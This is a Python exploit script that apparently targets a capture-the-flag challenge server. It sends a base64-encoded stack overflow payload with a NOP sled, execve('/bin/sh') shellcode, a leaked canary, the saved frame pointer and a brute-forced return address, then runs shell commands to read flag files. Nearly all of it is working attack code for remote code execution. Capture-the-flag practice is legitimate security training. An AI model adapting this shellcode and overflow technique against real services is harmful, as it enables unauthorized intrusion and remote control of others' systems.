#!/usr/bin/env python3
import base64
import re
import select
import socket
import struct
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10234
OFF_CANARY = 520
CANARY = bytes.fromhex("00ab31cca2ee43db")
SAVED_RBP = 0x00007FFFF81869B0

# execve("/bin/sh", 0, 0), x86_64, null-free.
SHELLCODE = (
    b"\x48\x31\xd2"                                  # xor rdx,rdx
    b"\x48\x31\xf6"                                  # xor rsi,rsi
    b"\x48\xbb\x2f\x62\x69\x6e\x2f\x73\x68\x00"      # mov rbx,"/bin/sh\0"
    b"\x53"                                          # push rbx
    b"\x48\x89\xe7"                                  # mov rdi,rsp
    b"\x48\x31\xc0\xb0\x3b"                          # mov al,59
    b"\x0f\x05"                                      # syscall
)


def recv_until(sock, marker, timeout=5.0):
    end = time.time() + timeout
    data = b""
    while marker not in data and time.time() < end:
        r, _, _ = select.select([sock], [], [], 0.2)
        if not r:
            continue
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data


def build(retaddr):
    body = b"\x90" * (OFF_CANARY - len(SHELLCODE) - 32)
    body += SHELLCODE
    body += b"\x90" * (OFF_CANARY - len(body))
    return body + CANARY + struct.pack("<Q", SAVED_RBP) + struct.pack("<Q", retaddr)


def attempt(retaddr):
    with socket.create_connection((HOST, PORT), timeout=8) as sock:
        recv_until(sock, b"Please enter your base 64 string:")
        sock.sendall(base64.b64encode(build(retaddr)) + b"\n")
        time.sleep(0.15)
        sock.sendall(b"id; /bin/cat flag 2>/dev/null; /bin/cat flag.txt 2>/dev/null; /bin/cat /home/*/flag* 2>/dev/null; /bin/cat /home/*/.flag* 2>/dev/null; echo __END__\n")
        data = recv_until(sock, b"__END__", timeout=1.2)
        return data


def main():
    # Saved caller RBP is 0x7ffff81869b0; callee buffer should be below it.
    guesses = list(range(0x7FFFF8186400, 0x7FFFF8186A00, 16))
    # Try middle of likely NOP sled first.
    guesses.sort(key=lambda x: abs(x - 0x7FFFF8186660))
    for addr in guesses:
        try:
            data = attempt(addr)
        except Exception as exc:
            print(f"{addr:#x} error {type(exc).__name__}: {exc}")
            continue
        text = data.decode("latin1", errors="replace")
        hit = re.search(r"FLAG-[A-Za-z0-9_{}:;,.@!#$%^&*+=?/\-]+", text)
        print(f"{addr:#x} len={len(data)} hit={bool(hit)} tail={text[-220:].replace(chr(10), '|')}")
        if hit:
            print("CANDIDATE_FLAG", hit.group(0))
            break


if __name__ == "__main__":
    main()
